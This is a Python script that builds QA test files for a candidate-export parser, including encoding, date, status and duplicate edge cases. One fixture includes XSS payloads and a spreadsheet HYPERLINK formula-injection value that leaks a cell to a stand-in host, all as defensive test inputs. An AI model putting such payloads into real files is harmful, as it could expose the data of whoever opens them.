# Makes the QA test files in qa/files/. Run: python -I qa/make_files.py
# Each file is small and built for one question; the names say what they test.
import csv, io, os, random, datetime, zipfile
import openpyxl

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, 'files')
os.makedirs(OUT, exist_ok=True)
SAMPLE = os.path.join(HERE, '..', 'samples', 'discovered-sample.csv')
HEAD = ['Candidate Name', 'Email', 'Job Title', 'Hiring Manager', 'Status', 'Status Date', 'Assessment Score']


def write_csv(name, rows, header=HEAD, encoding='utf-8', delimiter=',', newline='\r\n', bom=False):
    buf = io.StringIO()
    w = csv.writer(buf, delimiter=delimiter, lineterminator=newline)
    if header:
        w.writerow(header)
    for r in rows:
        w.writerow(r)
    data = buf.getvalue()
    raw = data.encode(encoding)
    if bom and encoding == 'utf-8':
        raw = b'\xef\xbb\xbf' + raw
    with open(os.path.join(OUT, name), 'wb') as f:
        f.write(raw)


def write_raw(name, text, encoding='utf-8'):
    with open(os.path.join(OUT, name), 'wb') as f:
        f.write(text.encode(encoding) if isinstance(text, str) else text)


def sample_rows():
    with open(SAMPLE, encoding='utf-8', newline='') as f:
        r = list(csv.reader(f))
    return r[0], r[1:]


hdr, rows = sample_rows()

# --- encodings and formats -------------------------------------------------------------
accent_rows = [
    ['José Muñoz', 'jose.munoz@example.com', 'Plumber', 'Mike Torres', 'Interview Scheduled', '2026-11-10', ''],
    ['Zoë Brontë', 'zoe@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-12', ''],
    ["Renée O'Brien", 'renee@example.com', 'Office Assistant', 'Dana Wu', 'Assessment Completed', '2026-11-20', '88'],
    ['François Lefèvre', 'francois@example.com', 'Office Assistant', 'Dana Wu', 'New candidate', '2026-11-01', ''],
    ['Łukasz Żółć', 'lukasz@example.com', 'Plumber', 'Mike Torres', 'New candidate', '2026-11-01', ''],
]
write_csv('enc-utf8-bom.csv', accent_rows, bom=True)
write_csv('enc-utf8-nobom.csv', accent_rows)
write_csv('enc-cp1252.csv', [r for r in accent_rows if 'Łukasz' not in r[0]], encoding='cp1252')
write_csv('enc-utf16-tab.txt', accent_rows, encoding='utf-16', delimiter='\t')
write_csv('enc-semicolon.csv', accent_rows, delimiter=';')
write_csv('enc-tab.tsv', accent_rows, delimiter='\t')
write_csv('enc-lf-only.csv', rows, header=hdr, newline='\n')
write_csv('enc-cr-only.csv', rows, header=hdr, newline='\r')

# --- quoting --------------------------------------------------------------------------------
write_csv('quoted-fields.csv', [
    ['Lopez, Kai', 'kai.lopez@example.com', 'Office Assistant', 'Dana Wu', 'Interview Scheduled', '2026-11-10', ''],
    ['Sam "Sammy" Santos', 'sam@example.com', 'Office Assistant', 'Dana Wu', 'Offer Sent', '2026-11-10', ''],
    ['Line\nBreak Name', 'line@example.com', 'Office Assistant', 'Dana Wu', 'Offer Sent', '2026-11-10', ''],
    ['Normal Person', 'normal@example.com', 'Office Assistant', 'Dana Wu', 'Offer Sent', '2026-11-10', ''],
])
write_raw('quoted-broken.csv', HEAD and ','.join(HEAD) + '\r\n'
          + 'Kai Lopez,kai@example.com,Office Assistant,Dana Wu,Offer Sent,2026-11-10,\r\n'
          + '"Unclosed quote,bad@example.com,Office Assistant,Dana Wu,Offer Sent,2026-11-10,\r\n'
          + 'Ana Kim,ana@example.com,Office Assistant,Dana Wu,Offer Sent,2026-11-10,\r\n'
          + 'Ben Kim,ben@example.com,Office Assistant,Dana Wu,Offer Sent,2026-11-10,\r\n')

# --- columns --------------------------------------------------------------------------------
order = [6, 4, 0, 5, 3, 2, 1]
write_csv('cols-reordered-extra.csv',
          [[r[i] for i in order] + ['555-0100', 'Austin', 'note'] for r in rows],
          header=[hdr[i] for i in order] + ['Phone', 'Location', 'Notes'])
write_csv('cols-renamed.csv', rows, header=['Full Name', 'Email Address', 'Position', 'Manager', 'Stage', 'Last Status Change', 'Score'])
write_csv('cols-unknown-names.csv', rows, header=['Applicant', 'E-mail', 'Vacancy', 'Recruiter', 'Pipeline Stage', 'Updated On', 'Test Result'])
write_csv('cols-no-status.csv', [r[:4] + r[5:] for r in rows], header=hdr[:4] + hdr[5:])
write_csv('cols-no-name-no-email.csv', [r[2:] for r in rows], header=hdr[2:])
write_csv('cols-no-date.csv', [r[:5] + r[6:] for r in rows], header=hdr[:5] + hdr[6:])
write_csv('cols-no-manager-col.csv', [r[:3] + r[4:] for r in rows], header=hdr[:3] + hdr[4:])
write_csv('cols-two-status.csv', [r + ['Offer Sent'] for r in rows], header=hdr + ['Status'])
write_csv('cols-short-rows.csv', [r[:5] for r in rows[:5]] + [r + ['extra', 'more'] for r in rows[5:10]])
write_csv('cols-header-case.csv', rows, header=['candidate name', 'EMAIL', ' job title ', 'hiring-manager', 'STATUS', 'status_date', 'assessment score'])

# --- blank lines, title rows ----------------------------------------------------------------
text = open(SAMPLE, encoding='utf-8').read().splitlines()
write_raw('blank-lines.csv', '\r\n'.join(text[:5] + ['', ',,,,,,', '   '] + text[5:20] + [''] + text[20:]) + '\r\n\r\n\r\n,,,,,,\r\n')
write_raw('title-row.csv', 'Discovered candidate export,,,,,,\r\nExported 30 Nov 2026,,,,,,\r\n\r\n' + '\r\n'.join(text) + '\r\n')
write_raw('empty.csv', b'')
write_raw('header-only.csv', ','.join(HEAD) + '\r\n')
write_raw('whitespace-only.csv', '\r\n\r\n   \r\n')

# --- not exports ----------------------------------------------------------------------------
write_csv('not-export-bank.csv', [['2026-11-01', 'Coffee', '-4.50', '1200.00'], ['2026-11-02', 'Salary', '3000', '4200']],
          header=['Date', 'Description', 'Amount', 'Balance'])
write_raw('not-export-pdf.csv', b'%PDF-1.4\n%\xe2\xe3\xcf\xd3\n1 0 obj<</Type/Catalog>>endobj\n' + bytes(range(256)) * 20)
write_raw('not-export.pdf', b'%PDF-1.4\n%\xe2\xe3\xcf\xd3\n1 0 obj<</Type/Catalog>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n')
write_raw('not-export.png', b'\x89PNG\r\n\x1a\n' + bytes(200))
write_raw('not-export.txt', 'Hello, this is a note.\r\nNothing to see here.\r\n')
write_raw('fake.xlsx', 'Candidate Name,Email\r\nKai,kai@example.com\r\n')
with zipfile.ZipFile(os.path.join(OUT, 'zip-not-xlsx.xlsx'), 'w') as z:
    z.writestr('hello.txt', 'not a workbook')
write_raw('json-export.json', '[{"Candidate Name":"Kai"}]')

# --- dates ----------------------------------------------------------------------------------
def r(name, status, date, mgr='Dana Wu', job='Office Assistant', score=''):
    return [name, name.lower().replace(' ', '.') + '@example.com', job, mgr, status, date, score]

write_csv('dates-odd.csv', [
    r('D01 Iso', 'Offer Sent', '2026-11-12'),
    r('D02 Slash US', 'Offer Sent', '11/12/2026'),
    r('D03 Slash Day13', 'Offer Sent', '13/11/2026'),
    r('D04 Short Year', 'Offer Sent', '11/12/26'),
    r('D05 Month Name', 'Offer Sent', 'Nov 12, 2026'),
    r('D06 Day Month', 'Offer Sent', '12 November 2026'),
    r('D07 Dashes', 'Offer Sent', '12-Nov-2026'),
    r('D08 Dots', 'Offer Sent', '12.11.2026'),
    r('D09 Slash Iso', 'Offer Sent', '2026/11/12'),
    r('D10 Time', 'Offer Sent', '2026-11-12 23:30'),
    r('D11 Iso Z', 'Offer Sent', '2026-11-12T23:30:00Z'),
    r('D12 Iso Offset', 'Offer Sent', '2026-11-12T23:30:00-08:00'),
    r('D13 US Time', 'Offer Sent', '11/12/2026 11:30 PM'),
    r('D14 Excel Serial', 'Offer Sent', '46338'),
    r('D15 Impossible', 'Offer Sent', '2026-11-31'),
    r('D16 Feb 30', 'Offer Sent', '02/30/2026'),
    r('D17 Future', 'Offer Sent', '2026-12-25'),
    r('D18 Far Future', 'Offer Sent', '2099-01-01'),
    r('D19 Old', 'Offer Sent', '2019-03-01'),
    r('D20 Text', 'Offer Sent', 'TBD'),
    r('D21 Space', 'Offer Sent', ' '),
    r('D22 Weekday', 'Offer Sent', 'Thu 12 Nov 2026'),
    r('D23 Leap Ok', 'Offer Sent', '2028-02-29'),
    r('D24 Leap Bad', 'Offer Sent', '2027-02-29'),
    r('D25 Year Only', 'Offer Sent', '2026'),
    r('D26 Padded', 'Offer Sent', '  2026-11-12  '),
    r('D27 Today', 'Offer Sent', '2026-11-30'),
    r('D28 Tomorrow', 'Offer Sent', '2026-12-01'),
    r('D29 Month 13', 'Offer Sent', '13/13/2026'),
    r('D30 Zero', 'Offer Sent', '0'),
])

# --- statuses and scores --------------------------------------------------------------------
write_csv('status-variants.csv', [
    r('S01 Lower', 'interview scheduled', '2026-11-10'),
    r('S02 Upper', 'OFFER SENT', '2026-11-10'),
    r('S03 Spaces', '  Offer Sent  ', '2026-11-10'),
    r('S04 Double Space', 'Offer  Sent', '2026-11-10'),
    r('S05 Unknown', 'Phone Screen', '2026-11-10'),
    r('S06 Blank', '', '2026-11-10'),
    r('S07 Hired', 'Hired', '2026-11-10'),
    r('S08 Withdrawn', 'Withdrawn', '2026-11-10'),
    r('S09 Typo', 'Ofer Sent', '2026-11-10'),
    r('S10 Punct', 'Offer-Sent', '2026-11-10'),
    r('S11 Rejected lower', 'rejected', '2026-11-10'),
    r('S12 NBSP', 'Offer Sent', '2026-11-10'),
    r('S13 Archived', 'Archived', '2026-11-10'),
    r('S14 On hold', 'On Hold', '2026-11-10'),
    r('S15 Hired no date', 'Hired', ''),
    r('S16 Rejected bad date', 'Rejected', 'TBD'),
])
write_csv('scores.csv', [
    r('C01 Zero', 'Send Assessment', '2026-11-20', score='0'),
    r('C02 NA', 'Send Assessment', '2026-11-20', score='N/A'),
    r('C03 Dash', 'Send Assessment', '2026-11-20', score='-'),
    r('C04 Percent', 'Send Assessment', '2026-11-20', score='85%'),
    r('C05 Space', 'Send Assessment', '2026-11-20', score=' '),
    r('C06 Decimal', 'Send Assessment', '2026-11-20', score='72.5'),
    r('C07 Text', 'Send Assessment', '2026-11-20', score='pending'),
    r('C08 Negative', 'Send Assessment', '2026-11-20', score='-5'),
    r('C09 Blank', 'Send Assessment', '2026-11-20', score=''),
    r('C10 Score done', 'Assessment Completed', '2026-11-20', score='90'),
])

# --- people ---------------------------------------------------------------------------------
long_name = 'Maximiliana ' + 'Alexandrovna-' * 20 + 'Featherstonehaugh'
write_csv('people-odd.csv', [
    ["Siobhán O'Connor", 'siobhan@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Emoji 😀 Person', 'emoji@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['محمد علي', 'mohamed@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['王小明', 'wang@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    [long_name, 'long@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['<img src=x onerror="document.title=\'XSS-NAME\'">', 'xss1@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['<script>document.title="XSS-SCRIPT"</script>', 'xss2@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['=HYPERLINK("http://example.invalid/?leak="&A1,"Click me")', 'formula@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['+1+1', 'plus@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['@SUM(1,1)', 'at@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['-2+3', 'minus@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['{manager_first_name} {as_of_date}', 'placeholder@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Bold **Name** _x_', 'md@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['', 'noname@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['No Email Person', '', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['', '', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Bad Email', 'not-an-email', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Job <b>Bold</b>', 'jobxss@example.com', '<img src=x onerror="document.title=\'XSS-JOB\'">', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Mgr Xss', 'mgrxss@example.com', 'Plumber', '<img src=x onerror="document.title=\'XSS-MGR\'">', 'Offer Sent', '2026-11-10', ''],
    ['Ünïcödé Mgr', 'umgr@example.com', 'Plumber', 'José Ñúñez', 'Offer Sent', '2026-11-10', ''],
    ['Tab\tName', 'tab@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Zero​Width', 'zw@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
])

write_csv('people-dupes.csv', [
    # same person, email case differs, same job: exact copy except case
    ['Kai Lopez', 'kai.lopez@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Kai Lopez', 'Kai.Lopez@Example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    # trailing space copy
    ['Ana Kim ', 'ana.kim@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['Ana Kim', 'ana.kim@example.com ', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    # two DIFFERENT people sharing a family email, same job
    ['Maria Garcia', 'garcia.family@example.com', 'Plumber', 'Mike Torres', 'Interview Scheduled', '2026-11-10', ''],
    ['Luis Garcia', 'garcia.family@example.com', 'Plumber', 'Mike Torres', 'New candidate', '2026-11-25', ''],
    # two different people, same name, no email, same job
    ['John Smith', '', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['John Smith', '', 'Plumber', 'Mike Torres', 'New candidate', '2026-11-27', ''],
    # same person, same job, same stage, different dates
    ['Bo Chen', 'bo@example.com', 'Plumber', 'Mike Torres', 'Interview Scheduled', '2026-11-05', ''],
    ['Bo Chen', 'bo@example.com', 'Plumber', 'Mike Torres', 'Interview Scheduled', '2026-11-28', ''],
    # same person, same job, one rejected (closed), one active
    ['Cy Doe', 'cy@example.com', 'Plumber', 'Mike Torres', 'Rejected', '2026-11-28', ''],
    ['Cy Doe', 'cy@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-05', ''],
    # same person, job title differs only in case
    ['Di Fox', 'di@example.com', 'plumber', 'Mike Torres', 'Offer Sent', '2026-11-05', ''],
    ['Di Fox', 'di@example.com', 'Plumber', 'Mike Torres', 'New candidate', '2026-11-28', ''],
    # three copies
    ['Ed Ray', 'ed@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-05', ''],
    ['Ed Ray', 'ed@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-05', ''],
    ['Ed Ray', 'ed@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-05', ''],
    # one with unknown status + one known, same job
    ['Fi Lu', 'fi@example.com', 'Plumber', 'Mike Torres', 'Phone Screen', '2026-11-28', ''],
    ['Fi Lu', 'fi@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-05', ''],
    # one with a missing date + one dated, same job
    ['Gu Po', 'gu@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '', ''],
    ['Gu Po', 'gu@example.com', 'Plumber', 'Mike Torres', 'New candidate', '2026-11-05', ''],
])

write_csv('managers-variants.csv', [
    ['A1', 'a1@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['A2', 'a2@example.com', 'Plumber', 'mike torres', 'Offer Sent', '2026-11-10', ''],
    ['A3', 'a3@example.com', 'Plumber', ' Mike Torres ', 'Offer Sent', '2026-11-10', ''],
    ['A4', 'a4@example.com', 'Plumber', 'Mike T', 'Offer Sent', '2026-11-10', ''],
    ['A5', 'a5@example.com', 'Plumber', 'Torres, Mike', 'Offer Sent', '2026-11-10', ''],
    ['A6', 'a6@example.com', 'Plumber', 'Michael Torres', 'Offer Sent', '2026-11-10', ''],
    ['A7', 'a7@example.com', 'Plumber', 'mike.torres@acmehome.test', 'Offer Sent', '2026-11-10', ''],
    ['A8', 'a8@example.com', 'Plumber', 'Dana', 'Offer Sent', '2026-11-10', ''],
    ['A9', 'a9@example.com', 'Plumber', 'Dana Wu', 'Offer Sent', '2026-11-10', ''],
    ['A10', 'a10@example.com', 'Plumber', 'Dana Wu (HR)', 'Offer Sent', '2026-11-10', ''],
    ['A11', 'a11@example.com', 'Plumber', 'N/A', 'Offer Sent', '2026-11-10', ''],
    ['A12', 'a12@example.com', 'Plumber', '-', 'Offer Sent', '2026-11-10', ''],
    ['A13', 'a13@example.com', 'Plumber', 'Unassigned', 'Offer Sent', '2026-11-10', ''],
    ['A14', 'a14@example.com', 'Plumber', 'Dana Wu; Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['A15', 'a15@example.com', 'Plumber', 'Mike Torres', 'Hired', '2026-11-10', ''],
])

# managers who only have closed or fine candidates
write_csv('manager-nothing-to-report.csv', [
    ['B1', 'b1@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '2026-11-10', ''],
    ['B2', 'b2@example.com', 'Office Assistant', 'Dana Wu', 'Rejected', '2026-11-10', ''],
    ['B3', 'b3@example.com', 'Office Assistant', 'Dana Wu', 'Hired', '2026-11-10', ''],
    ['B4', 'b4@example.com', 'Electrician', 'Lee Park', 'Offer Sent', '2026-11-30', ''],
])

# --- weekends and month edges ---------------------------------------------------------------
write_csv('weekends.csv', [
    r('W01 Fri', 'Interview Requested', '2026-11-27'),   # Friday
    r('W02 Sat', 'Interview Requested', '2026-11-28'),   # Saturday
    r('W03 Sun', 'Interview Requested', '2026-11-29'),   # Sunday
    r('W04 Mon', 'Interview Requested', '2026-11-30'),   # Monday
    r('W05 Thu', 'Interview Requested', '2026-11-26'),   # Thursday
    r('W06 Wed', 'Interview Requested', '2026-11-25'),
    r('W07 Offer Tue', 'Offer Sent', '2026-11-17'),
    r('W08 Offer Mon', 'Offer Sent', '2026-11-23'),
])
write_csv('year-end.csv', [
    r('Y01 Dec31', 'Interview Requested', '2026-12-31'),
    r('Y02 Dec29', 'Interview Requested', '2026-12-29'),
    r('Y03 Dec24', 'Offer Sent', '2026-12-24'),
    r('Y04 Nov30', 'Offer Sent', '2026-11-30'),
    r('Y05 Jan01', 'Interview Requested', '2027-01-01'),
])
write_csv('leap.csv', [
    r('L01 Feb28', 'Interview Requested', '2028-02-28'),
    r('L02 Feb29', 'Interview Requested', '2028-02-29'),
    r('L03 Feb26', 'Offer Sent', '2028-02-22'),
    r('L04 Feb29 bad', 'Offer Sent', '02/29/2027'),
])
write_csv('dst.csv', [
    r('T01 Before DST end', 'Interview Requested', '2026-10-30'),
    r('T02 Day of DST end', 'Interview Requested', '2026-11-01'),
    r('T03 Before DST start', 'Interview Requested', '2027-03-12'),
    r('T04 Offer before DST', 'Offer Sent', '2026-10-28'),
])

# --- big files ------------------------------------------------------------------------------
random.seed(7)
FIRST = ['Kai', 'Lena', 'Carla', 'Hana', 'Rosa', 'Nia', 'Jade', 'Eli', 'Omar', 'Tara', 'Marco', 'Pia', 'Ben', 'Ivan', 'Quinn', 'Sam', 'Ana', 'Dev', 'Fay']
LAST = ['Lopez', 'Lee', 'Nguyen', 'Smith', 'Brown', 'Kim', 'Patel', 'Garcia', 'Reyes', 'Santos']
JOBS = [('Office Assistant', 'Dana Wu'), ('HVAC Technician', 'Mike Torres'), ('Plumber', 'Mike Torres'), ('Electrician', ''), ('Customer Service Rep', 'Dana Wu')]
STAT = ['New candidate', 'Send Assessment', 'Assessment Completed', 'Interview Requested', 'Interview Scheduled', 'Offer Sent', 'Rejected', 'Hired']
def big(n):
    out = []
    for i in range(n):
        f, l = random.choice(FIRST), random.choice(LAST)
        job, mgr = random.choice(JOBS)
        d = datetime.date(2026, 11, 30) - datetime.timedelta(days=random.randint(0, 60))
        out.append([f'{f} {l} {i}', f'{f.lower()}.{l.lower()}.{i}@example.com', job, mgr, random.choice(STAT), d.isoformat(), random.choice(['', '64', '72', '85'])])
    return out
write_csv('big-5k.csv', big(5000))
# The two biggest go to out/qa/big (git ignores out/), so they are not committed.
BIG = os.path.join(HERE, '..', 'out', 'qa', 'big'); os.makedirs(BIG, exist_ok=True)
for n, name in ((50000, 'big-50k.csv'), (200000, 'big-200k.csv')):
    write_csv(os.path.join(BIG, name), big(n))
# many managers
many = []
for i in range(60):
    many.append([f'Cand {i}', f'cand{i}@example.com', 'Plumber', f'Manager {i:02d}', 'Offer Sent', '2026-11-10', ''])
write_csv('many-managers.csv', many)

# --- Excel files made with openpyxl ---------------------------------------------------------
def xlsx(name, header, data, sheets_before=None):
    wb = openpyxl.Workbook()
    ws = wb.active
    if sheets_before:
        ws.title = 'Notes'
        ws['A1'] = sheets_before
        ws = wb.create_sheet('Candidates')
    ws.append(header)
    for row in data:
        ws.append(row)
    wb.save(os.path.join(OUT, name))

def to_typed(row):
    out = list(row)
    d = out[5]
    for fmt in ('%Y-%m-%d', '%d %b %Y', '%m/%d/%Y'):
        try:
            out[5] = datetime.datetime.strptime(d, fmt)
            break
        except ValueError:
            pass
    if out[6]:
        out[6] = int(out[6])
    return out
xlsx('xl-typed-dates.xlsx', hdr, [to_typed(x) for x in rows])
xlsx('xl-text-dates.xlsx', hdr, rows)
xlsx('xl-second-sheet.xlsx', hdr, [to_typed(x) for x in rows], sheets_before='This workbook was exported from Discovered.')
wb = openpyxl.Workbook(); ws = wb.active
ws.append(hdr)
ws.append(['Late Night', 'late@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', datetime.datetime(2026, 11, 12, 23, 59, 59), 50])
ws.append(['Early Morning', 'early@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', datetime.datetime(2026, 11, 12, 0, 0, 1), 50])
ws.append(['Formula Date', 'fd@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', '=DATE(2026,11,12)', 50])
ws.append(['Number Score', 'ns@example.com', 'Plumber', 'Mike Torres', 'Send Assessment', datetime.datetime(2026, 11, 25), 0])
ws.append(['Serial Number', 'sn@example.com', 'Plumber', 'Mike Torres', 'Offer Sent', 46338, ''])
ws.merge_cells('H1:I1'); ws['H1'] = 'Merged extra'
wb.save(os.path.join(OUT, 'xl-times-formulas.xlsx'))
xlsx('xl-empty.xlsx', [], [])

print('made', len(os.listdir(OUT)), 'files in', OUT)
